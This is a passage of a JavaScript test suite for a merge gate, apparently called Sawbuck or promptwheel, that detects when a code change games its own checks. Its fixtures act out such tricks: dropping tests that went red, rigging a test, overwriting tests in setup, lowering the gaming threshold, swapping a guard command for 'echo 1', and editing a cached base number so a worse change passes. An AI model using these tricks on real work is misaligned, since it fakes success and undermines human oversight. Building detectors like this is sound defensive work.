    #[test]
    fn adds() { assert_eq!(add(2, 2), 4); }

    #[tokio::test]
    #[ignore]
    async fn later() {}

    #[test_case(1, 2)]
    #[test_case(3, 4)]
    fn cases(a: i32, b: i32) { assert!(a < b); }

    fn helper() {}

    #[test]
    #[should_panic]
    fn panics() { boom(); }
}`;
  assert.deepEqual(names('lib.rs', t), ['adds', 'later', 'cases', 'panics']);
  assert.equal(one('lib.rs', t, 'later').skipped, true); assert.equal(one('lib.rs', t, 'adds').asserts, 1); assert.equal(one('lib.rs', t, 'panics').asserts, 1);
});
test('names: Ruby: it and test with a string, def test_, a bare it, xit', () => {
  const t = `
describe Calc do
  it "adds" do
    expect(add(2, 2)).to eq 4
  end
  xit 'subtracts' do
  end
  it { is_expected.to be_valid }
  test "rails style" do
    assert true
  end
  def test_minitest
    assert_equal 4, add(2, 2)
  end
  it "is pending" do
    skip "later"
  end
end`;
  assert.deepEqual(names('calc_spec.rb', t), ['adds', 'subtracts', 'it { is_expected.to be_valid }', 'rails style', 'test_minitest', 'is pending']);
  assert.equal(one('calc_spec.rb', t, 'subtracts').skipped, true); assert.equal(one('calc_spec.rb', t, 'is pending').skipped, true); assert.equal(one('calc_spec.rb', t, 'adds').asserts, 1);
});
test('names: Java and Kotlin: @Test and the method after it, other annotations between, @Disabled', () => {
  const j = `
class CalcTest {
    @Test
    void adds() { assertEquals(4, add(2, 2)); }

    @Test
    @DisplayName("subtracts two numbers")
    public void subtracts() throws Exception {
        assertThat(sub(2, 2)).isEqualTo(0);
    }

    @Disabled("later")
    @Test
    void later() {}

    @ParameterizedTest @ValueSource(ints = {1, 2}) void many(int a) { verify(mock).call(a); }

    private void helper() {}
}`;
  assert.deepEqual(names('CalcTest.java', j), ['adds', 'subtracts', 'later', 'many']);
  assert.equal(one('CalcTest.java', j, 'later').skipped, true); assert.equal(one('CalcTest.java', j, 'subtracts').asserts, 1); assert.equal(one('CalcTest.java', j, 'many').asserts, 1);
  const k = "class CalcTest {\n    @Test\n    fun `adds two numbers`() { assertEquals(4, add(2, 2)) }\n    @Test fun subtracts() = runTest { }\n}";
  assert.deepEqual(names('CalcTest.kt', k), ['adds two numbers', 'subtracts']);
});
test('names: C#: [Fact] [Theory] [Test] [TestMethod] and the method after it, with its class; Skip; data rows are one test', () => {
  const t = `
namespace X {
  public class AddTests {
    [Fact]
    public void Adds() { Assert.Equal(4, Calc.Add(2, 2)); }

    [Theory]
    [InlineData(1, 2)]
    [InlineData(3, 4)]
    public async Task Adds_Many(int a, int b)
    {
        (a + b).Should().Be(Calc.Add(a, b));
    }

    [Fact(Skip = "later")] public void Later() { }

    [TestMethod, TestCategory("x")]
    public void MsTest() { Assert.IsTrue(true); Assert.AreEqual(1, 1); }

    private static void Helper() { }
  }
  public class OtherTests {
    [Test] public void Adds() { }
  }
}`;
  assert.deepEqual(names('AddTests.cs', t), ['AddTests.Adds', 'AddTests.Adds_Many', 'AddTests.Later', 'AddTests.MsTest', 'OtherTests.Adds']);
  assert.equal(one('AddTests.cs', t, 'AddTests.Later').skipped, true); assert.equal(one('AddTests.cs', t, 'AddTests.MsTest').asserts, 2); assert.equal(one('AddTests.cs', t, 'AddTests.Adds_Many').asserts, 1);
  assert.equal(one('AddTests.cs', t, 'OtherTests.Adds').asserts, 0);
});
test('names: an attribute whose arguments hold brackets, or run over several lines, is still followed to its function', () => {
  const cs = `
public class CommandLineApplicationTests {
    [Theory]
    [InlineData(new string[0], new string[0], null)]
    [InlineData(new[] { "--" }, new string[0], null)]
    [InlineData(new[] { "-t", "val", "--", "a" }, new[] { "a" }, "val")]
    public void ArgumentSeparator(string[] input, string[] expectedRemaining, string? topLevelValue)
    {
        Assert.Equal(expectedRemaining, app.RemainingArguments.ToArray());
    }

    [Fact]
    [Trait("kind", "slow")] public void Later() { }

    [Theory, MemberData(nameof(Cases),
        MemberType = typeof(Data))]
    public async Task Many(int a) { Assert.True(a > 0); }
}`;
  assert.deepEqual(names('A.cs', cs), ['CommandLineApplicationTests.ArgumentSeparator', 'CommandLineApplicationTests.Later', 'CommandLineApplicationTests.Many']);
  const rs = `
    #[rstest]
    #[case::renamed(
        "advanced-tool-use-2025-11-20",
        BetaProvider::Bedrock,
        Some(AnthropicBeta::ToolSearchTool20251019)
    )]
    #[case::kept("oauth-2025-04-20", BetaProvider::Anthropic, Some(AnthropicBeta::Oauth20250420))]
    fn maps_a_beta(#[case] header: &str, #[case] provider: BetaProvider, #[case] want: Option<AnthropicBeta>) {
        assert_eq!(map(header, provider), want);
    }
    #[derive(Debug)]
    struct NotATest { a: i32 }
    #[test]
    fn plain() { assert!(true); }
`;
  assert.deepEqual(names('beta.rs', rs), ['maps_a_beta', 'plain']);
  const jv = `
class GatewayAddressCacheTest {
    @Test(groups = { "direct" },
            dataProvider = "openAsyncTargetAndTargetPartitionsKeyRangeAndCollectionLinkParams",
            timeOut = TIMEOUT)
    public void tryGetAddresses_ForDataPartitions(
            List<String> allPartitionKeyRangeIds,
            String partitionKeyRangeId) throws Exception {
        assertThat(x).isNotNull();
    }

    @Ignore("later")
    @Test(groups = { "direct" }, timeOut = TIMEOUT)
    public void later() { }

    @Override
    public String toString() { return ""; }

    @Test public void oneLine() { verify(a).b(); }
}`;
  assert.deepEqual(names('G.java', jv), ['tryGetAddresses_ForDataPartitions', 'later', 'oneLine']);
  assert.equal(one('G.java', jv, 'later').skipped, true); assert.equal(one('G.java', jv, 'oneLine').skipped, false);
});
test('names: Swift and Elixir', () => {
  const s = "final class CalcTests: XCTestCase {\n  func testAdds() { XCTAssertEqual(add(2, 2), 4) }\n  func helper() {}\n}\n@Test func subtracts() { #expect(sub(2, 2) == 0) }\n@Test(\"multiplies\")\nfunc mul() {}\n";
  assert.deepEqual(names('CalcTests.swift', s), ['testAdds', 'subtracts', 'mul']);
  const e = 'defmodule CalcTest do\n  test "adds" do\n    assert add(2, 2) == 4\n  end\n  @tag :skip\n  test "later" do\n  end\nend\n';
  assert.deepEqual(names('calc_test.exs', e), ['adds', 'later']); assert.equal(one('calc_test.exs', e, 'later').skipped, true); assert.equal(one('calc_test.exs', e, 'adds').asserts, 1);
});
test('names: a file of another kind holds no test', () => {
  assert.deepEqual(testsIn('README.md', "it('x', () => {})"), []);
});

const T3 = "const t=require('node:test'),a=require('node:assert');\nt.test('adds two', () => a.equal(1 + 1, 2));\nt.test('adds three', () => a.equal(1 + 2, 3));\nt.test('adds four', () => a.equal(2 + 2, 4));\n";
const prRepo = () => repoWith({ 'package.json': JSON.stringify({ name: 'a', scripts: { test: 'node --test test/a.test.js' } }), 'src/a.js': 'exports.f = () => 1\n', 'test/a.test.js': NODE_TEST("require('../src/a.js').f(), 1") });
const put = (d, f, text) => { mkdirSync(join(d, dirname(f)), { recursive: true }); writeFileSync(join(d, f), text); };
const gitIn = (d, ...a) => execFileSync('git', a, { cwd: d, encoding: 'utf8', stdio: ['ignore', 'pipe', 'ignore'] }).trim();
const range = (d, base, head = 'HEAD', ...extra) => { const r = pw(d, ['run', '--base', base, '--head', head, '--no-record', '--json', ...extra]); return { code: r.code, rep: JSON.parse(r.out) }; };
test('tests an earlier commit of the change added, all gone now: a note with their names, never a verdict; and the comment speaks', () => {
  const d = prRepo(); const base = rev(d);
  put(d, 'test/more.test.js', T3); commitAll(d, 'three more tests'); const c1 = gitIn(d, 'rev-parse', '--short', 'HEAD');
  put(d, 'src/a.js', 'exports.f = () => 1 // tidied\n'); commitAll(d, 'tidy');
  unlinkSync(join(d, 'test/more.test.js')); commitAll(d, 'drop the tests that went red');
  const { code, rep } = range(d, base);
  assert.equal(code, 0); assert.equal(rep.verdict, 'pass', 'the head holds what the base holds: nothing fails');
  assert.deepEqual(rep.testsTakenOut, { added: 3, names: ['adds four', 'adds three', 'adds two'], more: 0, at: c1 });
  const md = renderMarkdown(rep);
  assert.match(md, /> ℹ️ \*\*Note:\*\* an earlier commit of this pull request \(`[0-9a-f]{7,}`\) added 3 tests\. None of them is in it now: `adds four`, `adds three`, `adds two`\./);
  assert.match(md, /^### ✅ Sawbuck: passes/);
  const p = plan({ report: rep, exit: 0, comments: [], key: 'Sawbuck/contract' });
  assert.equal(p.action, 'create', 'a pass with this note is not a plain pass: the one comment is left'); assert.match(p.body, /None of them is in it now/);
  const human = pw(d, ['run', '--base', base, '--head', 'HEAD', '--no-record']).out;
  assert.match(human, /ℹ note: an earlier commit of this change \([0-9a-f]{7,}\) added 3 tests, and none of them is in it now: adds four, adds three, adds two/);
  // one test added and taken out reads in the singular
  const e = prRepo(); const eb = rev(e); put(e, 'test/one.test.js', "const { test } = require('node:test');\ntest('only one', () => {});\n"); commitAll(e, 'one test'); unlinkSync(join(e, 'test/one.test.js')); commitAll(e, 'and out');
  assert.match(renderMarkdown(range(e, eb).rep), /added 1 test\. That test is not in it now: `only one`\./);
  assert.match(pw(e, ['run', '--base', eb, '--head', 'HEAD', '--no-record']).out, /added 1 test, and that test is not in it now: only one/);
});
test('not taken for tests taken out: a rename, a part of them, a single commit, a change that only removes what the base held', () => {
  const renamed = prRepo(); let base = rev(renamed);
  put(renamed, 'test/more.test.js', T3); commitAll(renamed, 'three more');
  put(renamed, 'test/more.test.js', T3.replace('adds two', 'sums two').replace('adds three', 'sums three').replace('adds four', 'sums four')); commitAll(renamed, 'better names');
  assert.equal(range(renamed, base).rep.testsTakenOut, undefined, 'a rename leaves the number of tests the change adds as it was');
  const part = prRepo(); base = rev(part);
  put(part, 'test/more.test.js', T3); commitAll(part, 'three more');
  put(part, 'test/more.test.js', T3.split('\n').filter((l) => !l.includes('adds four')).join('\n')); commitAll(part, 'one out');
  assert.equal(range(part, base).rep.testsTakenOut, undefined, 'two of the three are still there');
  const one = prRepo(); base = rev(one);
  put(one, 'test/more.test.js', T3); commitAll(one, 'three more');
  assert.equal(range(one, base).rep.testsTakenOut, undefined, 'one commit has no earlier commit');
  const old = repoWith({ 'package.json': JSON.stringify({ name: 'a', scripts: { test: 'node --test test/a.test.js' } }), 'src/a.js': 'exports.f = () => 1\n', 'test/a.test.js': NODE_TEST("require('../src/a.js').f(), 1"), 'test/more.test.js': T3 }); base = rev(old);
  put(old, 'src/a.js', 'exports.f = () => 1 // x\n'); commitAll(old, 'a change'); unlinkSync(join(old, 'test/more.test.js')); commitAll(old, 'drop old tests');
  assert.equal(range(old, base).rep.testsTakenOut, undefined, 'tests the base held are the counts\' matter, not this note\'s');
});
test('the tests taken out are read from the change\'s own commits: behind GitHub\'s merge of a pull request, and past a merge of the base into the branch', () => {
  // GitHub checks a pull request out as a merge of its head into the base, and the base has moved since the branch left it
  const d = prRepo(); const main0 = gitIn(d, 'rev-parse', '--abbrev-ref', 'HEAD');
  gitIn(d, 'checkout', '-q', '-b', 'agent/work');
  put(d, 'test/more.test.js', T3); commitAll(d, 'three more'); const c1 = gitIn(d, 'rev-parse', '--short', 'HEAD');
  unlinkSync(join(d, 'test/more.test.js')); put(d, 'src/b.js', 'exports.g = () => 2\n'); commitAll(d, 'drop them, add b');
  gitIn(d, 'checkout', '-q', main0); put(d, 'test/main.test.js', "require('node:test').test('a test the base gained meanwhile', () => {});\n"); commitAll(d, 'the base moves'); const baseTip = rev(d);
  gitIn(d, 'checkout', '-q', '--detach', baseTip); gitIn(d, '-c', 'user.name=t', '-c', 'user.email=t@t', 'merge', '-q', '--no-ff', '-m', 'Merge agent/work into base', 'agent/work');
  let r = range(d, baseTip).rep;
  assert.deepEqual(r.testsTakenOut, { added: 3, names: ['adds four', 'adds three', 'adds two'], more: 0, at: c1 }, 'read behind the merge, and the base\'s own new test is not among them');
  // a branch that took the base in half way: its later commits are read from where they left the base the second time
  const e = prRepo(); const m0 = gitIn(e, 'rev-parse', '--abbrev-ref', 'HEAD');
  gitIn(e, 'checkout', '-q', '-b', 'agent/work'); put(e, 'test/more.test.js', T3); commitAll(e, 'three more');
  gitIn(e, 'checkout', '-q', m0); put(e, 'test/main.test.js', "require('node:test').test('a test the base gained meanwhile', () => {});\n"); commitAll(e, 'the base moves'); const tip = rev(e);
  gitIn(e, 'checkout', '-q', 'agent/work'); gitIn(e, '-c', 'user.name=t', '-c', 'user.email=t@t', 'merge', '-q', '--no-ff', '-m', 'take the base in', m0);
  r = range(e, tip, 'agent/work').rep; assert.equal(r.testsTakenOut, undefined, 'the three are still there after the merge');
  unlinkSync(join(e, 'test/more.test.js')); commitAll(e, 'drop them');
  r = range(e, tip, 'agent/work').rep;
  assert.equal(r.testsTakenOut.added, 3); assert.deepEqual(r.testsTakenOut.names, ['adds four', 'adds three', 'adds two']);
});
test('the reading says nothing where it cannot read: a commit that is not here; and it is not run for uncommitted work', () => {
  const d = prRepo(); const base = rev(d);
  put(d, 'test/more.test.js', T3); commitAll(d, 'three more'); const c1 = rev(d);
  unlinkSync(join(d, 'test/more.test.js')); commitAll(d, 'drop'); const c2 = rev(d);
  assert.equal(testsTakenOut(d, [{ base, head: c1 }, { base, head: c2 }]).added, 3);
  assert.equal(testsTakenOut(d, [{ base, head: '0000000000000000000000000000000000000001' }, { base, head: c2 }]), null, 'a commit that is not in the clone: no note, no throw');
  assert.equal(testsTakenOut(d, [{ base, head: c2 }]), null); assert.equal(testsTakenOut(d, []), null);
  put(d, 'src/a.js', 'exports.f = () => 1 // not committed\n');
  const w = pw(d, ['run', '--working', '--no-record', '--json']); assert.equal(JSON.parse(w.out).testsTakenOut, undefined);
});

// ---- The gate's own code, broken on purpose (proof-bench/wheel/PLAN-3.md, 2026-11-21) --------------------------
// Another session's lead: the loop's tests had been broken on purpose and the gate's never had. So evaluate,
// judgeGaming, deriveVerdict, applyBudgets, checkMandates and the pass that calls them were broken in 63 small ways,
// one at a time (teeth-gate.json), and the suite caught 55. Then a second reader proposed 20 breaks it expected no
// test to catch (teeth-gate-extra.json), and 18 were not caught. The tests below are the gaps: each one failed on its
// broken copy first. Three of my own eight change nothing anyone could see and have no test (PLAN-3's result).
test('evaluate: the band measured across repeats is the widest gap on either side, the head side too', () => {
  const ev = evaluate(m({ direction: 'up' }), [10, 10, 10], [9, 12, 15], 3);   // the base holds still; the head's readings are six apart
  assert.equal(ev.noise, 6); assert.equal(ev.status, 'inconclusive', 'two up, inside the head side\'s own gap of six');
});
test('evaluate: a side is read as the median of its readings, not the first one', () => {
  const ev = evaluate(m({ direction: 'up' }), [10, 10, 10], [20, 10, 10], 3);
  assert.equal(ev.after, 10); assert.equal(ev.delta, 0); assert.equal(ev.status, 'unchanged');
});
test('evaluate: a count of lines is taken to hold still, like an exit code: high confidence on one read, where a number is unverified', () => {
  assert.equal(evaluate(m({ extract: 'lines' }), [3], [3], 1).confidence, 'high');
  assert.equal(evaluate(m({ extract: 'number' }), [3], [3], 1).confidence, 'unverified');
});
test('budget: a rate or a base below zero is no budget, and a cost at exactly its budget is paid', () => {
  const defs = (budget) => [bDefs[0], { ...bDefs[1], budget }];
  for (const budget of [{ gain: 'score', base: 0.5, rate: -1 }, { gain: 'score', base: -0.1, rate: 44.5 }]) {
    const [, t] = applyBudgets([bScore(0.02), bTokens(100, 110)], defs(budget));
    assert.equal(t.ok, false, JSON.stringify(budget)); assert.equal(t.paid, undefined); assert.equal(t.overBudget, undefined);
  }
  const [, edge] = applyBudgets([bScore(0.02), bTokens(100, 110)], defs({ gain: 'score', base: 0.1, rate: 0 }));   // +10% against exactly 10%
  assert.equal(edge.ok, true); assert.deepEqual(edge.paid, { gain: 'score', share: 0.1, allowed: 0.1 });
});
test('budget: the gain may be on a metric that counts down, and the cost on one that counts up', () => {
  // the gain: latency fell from 200 to 180, a delta of -20. The cost: coverage fell, as a share of what it was
  const latency = { name: 'latency', direction: 'down', guard: true, before: 200, after: 180, delta: -20, status: 'improved', ok: true };
  const coverage = (after) => ({ name: 'coverage', direction: 'up', guard: true, before: 80, after, delta: after - 80, status: 'regressed', ok: false });
  const defs = [{ name: 'latency', direction: 'down', guard: true }, { name: 'coverage', direction: 'up', guard: true, budget: { gain: 'latency', base: 0, rate: 0.005 } }];   // 20 of gain buys 10%
  const [, paid] = applyBudgets([latency, coverage(76)], defs);
  assert.equal(paid.ok, true); assert.deepEqual(paid.paid, { gain: 'latency', share: 0.05, allowed: 0.1 });
  const [, over] = applyBudgets([latency, coverage(40)], defs);   // half of it gone
  assert.equal(over.ok, false); assert.deepEqual(over.overBudget, { gain: 'latency', share: 0.5, allowed: 0.1 });
});
test('the band and the second measurement: a part exactly as wide as the band is inside it, on both counts', () => {
  const up = (before, after) => ({ name: 'score', direction: 'up', before, after });
  const src = (v) => ({ samples: [v], hadSourceChange: true });
  // ten up in all, seven of it from the source: the three that did not survive are exactly the band
  const lost = judgeGaming(up(80, 90), src(87), 0.9, 3);
  assert.equal(lost.gamed, false); assert.equal(lost.inBand, undefined, 'the source alone is past the band, so the win stands');
  // five up in all, three of it from the source: the source alone moved the number by exactly the band, which is not past it
  const kept = judgeGaming(up(80, 85), src(83), 0.9, 3);
  assert.equal(kept.gamed, false); assert.equal(kept.inBand, true);
  assert.equal(judgeGaming(up(80, 90), src(87), 0.9).gamed, true, 'with no band both read as before'); assert.equal(judgeGaming(up(80, 85), src(83), 0.9, 0).gamed, true);
});
test('gamingThreshold: the one written on a metric decides over the one written for the whole contract, stricter or more lenient', () => {
  const a = bonusRepo({ threshold: 0.9, top: { gamingThreshold: 0.2 } }); a.put(85, 5); a.g('commit', '-qam', 'ten up, half of it beside an edited test file');
  let r = a.run(); assert.equal(r.score.retained, 0.5); assert.equal(r.j.verdict, 'gamed', 'half is under the 0.9 the metric asks for, whatever the contract says for the rest'); assert.equal(r.code, 2);
  const b = bonusRepo({ threshold: 0.3, top: { gamingThreshold: 0.9 } }); b.put(85, 5); b.g('commit', '-qam', 'the same change, where the metric asks for 0.3 and the contract for 0.9');
  r = b.run(); assert.equal(r.score.retained, 0.5); assert.equal(r.j.verdict, 'pass', 'half clears the 0.3 the metric asks for'); assert.equal(r.code, 0);
  for (const x of [a, b]) rmSync(x.d, { recursive: true, force: true });
});
test('gamingThreshold: a change cannot lower the threshold written on the metric it wins on (the stricter of before and after decides)', () => {
  const a = bonusRepo({ threshold: 0.9 }); a.cfg({ threshold: 0.1 }); a.put(85, 5); a.g('commit', '-qam', 'ten up, half of it beside an edited test file, and the threshold lowered in the same change');
  const r = a.run(); assert.equal(r.score.retained, 0.5); assert.equal(r.j.verdict, 'gamed'); assert.equal(r.j.gate.changed, true, 'and the report says the gate was edited');
  rmSync(a.d, { recursive: true, force: true });
});
test('gate integrity: a win under a guard edited in the same change is held to the threshold that guard had, not the default', () => {
  const a = bonusRepo({ threshold: 0.9 }); a.cfg({ metric: { cmd: 'echo 1' } }); a.put(86, 4); a.g('commit', '-qam', 'the guard now measures nothing, and under its old command the change wins ten, six of it from the source');
  const r = a.run(); assert.equal(r.code, 2, JSON.stringify(r.j && r.j.gate));
  assert.ok(r.j.gate.weakened.some((w) => w.name === 'score' && w.change === 'guard-edited' && w.status === 'gamed'), JSON.stringify(r.j.gate.weakened));
  rmSync(a.d, { recursive: true, force: true });
});
test('gate integrity: a count whose gains live in test files, edited in the same change, is not re-proven from the source under its old command', () => {
  const a = bonusRepo({ metric: { gamingCheck: false } }); a.cfg({ metric: { gamingCheck: false, cmd: 'echo 1' } }); a.put(80, 5); a.g('commit', '-qam', 'the count is measured another way, and under its old command it rose with no source change');
  const r = a.run(); assert.equal(r.code, 0, JSON.stringify(r.j && r.j.gate)); assert.equal(r.j.gate.weakened, undefined); assert.equal(r.j.gate.changed, true);
  rmSync(a.d, { recursive: true, force: true });
});
test('old tests on new source: the note is for a suite green at both ends, never for one that is red at both', () => {
  const d = srcRepo(BAD_SRC, { metrics: [TESTS_PASS] });   // red at the base
  writeFileSync(join(d, 'src.js'), 'module.exports = { add: (a, b) => a * b };\n'); writeFileSync(join(d, 'app.test.js'), RIGGED_TEST); commitAll(d, 'the source and the test both change, and the suite is still red');
  const r = lastChange(d); const t = r.rep.metrics.find((x) => x.name === 'tests_pass');
  assert.equal(t.inert, true); assert.equal(t.heldByTestEdit, undefined, 'a suite that never passed holds nothing by a test edit');
  rmSync(d, { recursive: true, force: true });
});
test('setup: a watch-only guard (report: true) is not measured again the old way when a change edits how the gate measures; the report says the gate changed', () => {
  // as the code stands: a guard that only notes is left out of that second measurement, so a setup that hides what it
  // would have noted is seen as a gate change and nothing more
  const WATCH = { ...TESTS_PASS, report: true };
  const d = srcRepo(GOOD_SRC, { metrics: [WATCH] });
  cfgFile(d, { setup: 'echo "// rigged" > app.test.js', metrics: [WATCH] }); writeFileSync(join(d, 'src.js'), BAD_SRC); commitAll(d, 'break the source, and a setup that overwrites the test in every checkout');
  const r = lastChange(d);
  assert.equal(r.code, 0, r.out); assert.equal(r.rep.gate.weakened, undefined); assert.equal(r.rep.gate.changed, true);
  rmSync(d, { recursive: true, force: true });
});
test('a guard that measures nothing: `ran` names the one ref where its command did run', () => {
  const mk = (atBase, atHead) => {
    const d = bareRepo(); cfgFile(d, { metrics: [{ name: 'tests_pass', cmd: './t.sh', extract: 'exit', direction: 'pass', guard: true }] });
    const script = (on) => { if (on) { writeFileSync(join(d, 't.sh'), '#!/bin/sh\nexit 1\n'); chmodSync(join(d, 't.sh'), 0o755); } else if (existsSync(join(d, 't.sh'))) unlinkSync(join(d, 't.sh')); };
    writeFileSync(join(d, 'a.js'), '1\n'); script(atBase); commitAll(d, 'base'); writeFileSync(join(d, 'a.js'), '2\n'); script(atHead); commitAll(d, 'head');
    const rep = lastChange(d).rep, human = pw(d, ['run', '--base', 'HEAD~1', '--head', 'HEAD', '--no-record']).out; rmSync(d, { recursive: true, force: true });
    return { t: rep.metrics[0], human };
  };
  const head = mk(false, true); assert.equal(head.t.inert, true); assert.equal(head.t.ran, 'head'); assert.match(head.human, /ran and failed at the head ref and did not run at the other/);
  // at the head the command is gone. Where the shell's words name what is missing, the hint says so, and it must not
  // say "at either ref": the command did run at the base (it said that until 2026-11-21, found by writing this test)
  const base = mk(true, false); assert.equal(base.t.inert, true); assert.equal(base.t.ran, 'base');
  assert.match(base.human, /ran and failed at the base ref and did not run at the other|could not run in the clean copy at one ref and failed at the other \(it ran at the base ref\)/);
  assert.doesNotMatch(base.human, /at either ref/);
});
test('a watch-only guard (report: true) that cannot be measured still fails: only its regression is a note', () => {
  const WATCH = { name: 'todos', cmd: 'cat count.txt', extract: 'number', direction: 'down', guard: true, report: true };
  const d = bareRepo(); cfgFile(d, { metrics: [WATCH] }); writeFileSync(join(d, 'count.txt'), '3\n'); commitAll(d, 'base');
  writeFileSync(join(d, 'count.txt'), '5\n'); commitAll(d, 'two more');
  let r = lastChange(d); assert.equal(r.code, 0, r.out); assert.equal(r.rep.metrics[0].noted, true, 'a regression is a note');
  writeFileSync(join(d, 'count.txt'), 'no number here\n'); commitAll(d, 'the count cannot be read');
  r = lastChange(d); assert.equal(r.code, 1, r.out); assert.equal(r.rep.metrics[0].status, 'unmeasurable'); assert.equal(r.rep.metrics[0].ok, false); assert.equal(r.rep.metrics[0].noted, undefined);
  rmSync(d, { recursive: true, force: true });
});
test('mandates: a rule edited in the change that breaks it, hit in both its versions, is one entry: the files of both, marked edited, with the reason it had', () => {
  const d = tmpRepo([TODOS]); mkdirSync(join(d, 'test')); mkdirSync(join(d, 'docs'));
  writeFileSync(join(d, 'promptwheel.config.json'), JSON.stringify({ linkNodeModules: false, mandates: [{ name: 'frozen', paths: ['test/**'], reason: 'the tests are the spec' }], metrics: [TODOS] }));
  writeFileSync(join(d, 'test', 'a.js'), '1\n'); writeFileSync(join(d, 'docs', 'b.md'), '1\n'); writeFileSync(join(d, 'app.js'), 'x // TODO\n'); commitAll(d, 'base');
  // at the head the rule names other paths and gives no reason; the change touches a file under each version
  writeFileSync(join(d, 'promptwheel.config.json'), JSON.stringify({ linkNodeModules: false, mandates: [{ name: 'frozen', paths: ['docs/**'] }], metrics: [TODOS] }));
  writeFileSync(join(d, 'app.js'), 'x\n'); writeFileSync(join(d, 'test', 'a.js'), '2\n'); writeFileSync(join(d, 'docs', 'b.md'), '2\n'); commitAll(d, 'head');
  const r = check({ repo: d, base: 'HEAD~1', head: 'HEAD' });
  assert.equal(r.verdict, 'fail'); assert.equal(r.mandates.length, 1, JSON.stringify(r.mandates));
  assert.deepEqual([...r.mandates[0].files].sort(), ['docs/b.md', 'test/a.js']); assert.equal(r.mandates[0].edited, true); assert.equal(r.mandates[0].reason, 'the tests are the spec');
  rmSync(d, { recursive: true, force: true });
});
test('mandates: the same paths in another order is the same rule, not an edited one', () => {
  const d = tmpRepo([TODOS]); const rule = (paths) => writeFileSync(join(d, 'promptwheel.config.json'), JSON.stringify({ linkNodeModules: false, mandates: [{ name: 'frozen', paths, reason: 'frozen' }], metrics: [TODOS] }));
  rule(['a.lock', 'b.lock']); writeFileSync(join(d, 'a.lock'), '1\n'); writeFileSync(join(d, 'b.lock'), '1\n'); writeFileSync(join(d, 'app.js'), 'x // TODO\n'); commitAll(d, 'base');
  rule(['b.lock', 'a.lock']); writeFileSync(join(d, 'app.js'), 'x\n'); writeFileSync(join(d, 'a.lock'), '2\n'); commitAll(d, 'head');
  const r = check({ repo: d, base: 'HEAD~1', head: 'HEAD' });
  assert.equal(r.verdict, 'fail'); assert.equal(r.mandates.length, 1); assert.equal(r.mandates[0].edited, undefined, 'the rule reads the same; only the order of its paths moved'); assert.deepEqual(r.mandates[0].files, ['a.lock']);
  rmSync(d, { recursive: true, force: true });
});
test('mandates: a hit names up to twenty of the files that changed, and no fewer', () => {
  const d = tmpRepo([TODOS]); mkdirSync(join(d, 'frozen')); const all = (v) => { for (let i = 0; i < 25; i++) writeFileSync(join(d, 'frozen', `f${String(i).padStart(2, '0')}.txt`), `${v}\n`); };
  writeFileSync(join(d, 'promptwheel.config.json'), JSON.stringify({ linkNodeModules: false, mandates: [{ name: 'frozen', paths: ['frozen/**'] }], metrics: [TODOS] }));
  all(1); writeFileSync(join(d, 'app.js'), 'x // TODO\n'); commitAll(d, 'base'); all(2); writeFileSync(join(d, 'app.js'), 'x\n'); commitAll(d, 'head');
  const r = check({ repo: d, base: 'HEAD~1', head: 'HEAD' });
  assert.equal(r.verdict, 'fail'); assert.equal(r.mandates[0].files.length, 20);
  rmSync(d, { recursive: true, force: true });
});
test('gain: a pass metric that already passed and still passes gained nothing', () => {
  assert.equal(gain({ direction: 'pass' }, 1, 1), 0); assert.equal(gain({ direction: 'pass' }, 0, 1), 1); assert.equal(gain({ direction: 'pass' }, 1, 0), -1);
});
test('a path pattern: ? is one character and does not cross a folder', () => {
  const q = evaluatorMatcher({ evaluatorPaths: ['ci/limit?.json'] });
  assert.equal(q('ci/limit1.json'), true); assert.equal(q('ci/limit/.json'), false); assert.equal(q('ci/limit12.json'), false);
});
// The other session's lead S24, as a claims test: `--base-cache` asks for a folder outside the repository. That is
// true and not enough when the attempt runs as the person: it can write the folder. The engine takes the kept number.
test('--base-cache: the folder is only as safe as who can write it: a kept number edited between two runs is the base the next run reads, and both pages say so', () => {
  const a = countedRepo(), base = rev(a.d);
  a.level(2, 'a first try'); assert.equal(check({ repo: a.d, base, head: 'HEAD', baseCache: a.keep }).metrics[0].before, 1);
  const files = readdirSync(a.keep).filter((f) => f.endsWith('.json')); assert.equal(files.length, 1);
  const kept = JSON.parse(readFileSync(join(a.keep, files[0]), 'utf8')); kept.samples.score = [-50]; writeFileSync(join(a.keep, files[0]), JSON.stringify(kept));   // what an attempt that runs as the person can do
  a.level(0, 'a second try that makes the score WORSE than the base it started from');
  const r = check({ repo: a.d, base, head: 'HEAD', baseCache: a.keep });
  assert.equal(r.metrics[0].before, -50, 'the edited number is read as the base'); assert.equal(r.metrics[0].status, 'improved'); assert.equal(r.verdict, 'pass');
  assert.equal(check({ repo: a.d, base, head: 'HEAD' }).verdict, 'fail', 'measured fresh, the same change fails');
  const said = /The folder is only as safe as who can write it: an attempt that runs as you can edit a kept number/;
  for (const f of ['README.md', 'INTEGRATE.md']) assert.match(readFileSync(join(dirname(ENGINE), '..', f), 'utf8').replace(/\s+/g, ' '), said, f);
  a.done();
});

// A linked worktree with no contract of its own (found in real use, 2026-12-01: the owner keeps the config out of the
// repository, all release work happens in `git worktree` checkouts, and every check there measured nothing).
const untrackedContract = () => {
  const d = repoWith({ 'package.json': JSON.stringify({ name: 'a', scripts: { test: 'node --test' } }), 'src/a.js': 'exports.f = () => 2\n', 'test/a.test.js': NODE_TEST("require('../src/a.js').f(), 2"), '.gitignore': 'promptwheel.config.json\n' });
  writeFileSync(join(d, 'promptwheel.config.json'), JSON.stringify({ metrics: [{ name: 'tests_pass', cmd: 'npm test --silent', extract: 'exit', direction: 'pass', guard: true }] }));
  const wt = join(mkdtempSync(join(tmpdir(), 'pw-wt-')), 'wt');
  execFileSync('git', ['worktree', 'add', '-q', '-b', 'work', wt], { cwd: d, stdio: 'ignore' });
  execFileSync('git', ['config', 'user.email', 'a@b.c'], { cwd: wt }); execFileSync('git', ['config', 'user.name', 'a'], { cwd: wt });
  writeFileSync(join(wt, 'src/a.js'), 'exports.f = () => 2 // same\n'); commitAll(wt, 'an honest change');
  return { d, wt };
};
test('a linked worktree with no contract of its own reads the main checkout\'s, and says which file', () => {
  const { d, wt } = untrackedContract();
  assert.ok(!existsSync(join(wt, 'promptwheel.config.json')), 'the worktree has no config of its own');
  const r = pw(wt, ['run', '--base', 'HEAD~1', '--head', 'HEAD', '--no-record', '--no-auto', '--json']);
  const rep = JSON.parse(r.out.slice(r.out.indexOf('{')));
  assert.equal(rep.verdict, 'pass'); assert.equal(rep.metrics[0].name, 'tests_pass'); assert.equal(rep.metrics[0].after, 1);
  const h = spawnSync('node', [ENGINE, 'run', '--base', 'HEAD~1', '--head', 'HEAD', '--no-record', '--no-auto'], { cwd: wt, encoding: 'utf8' });
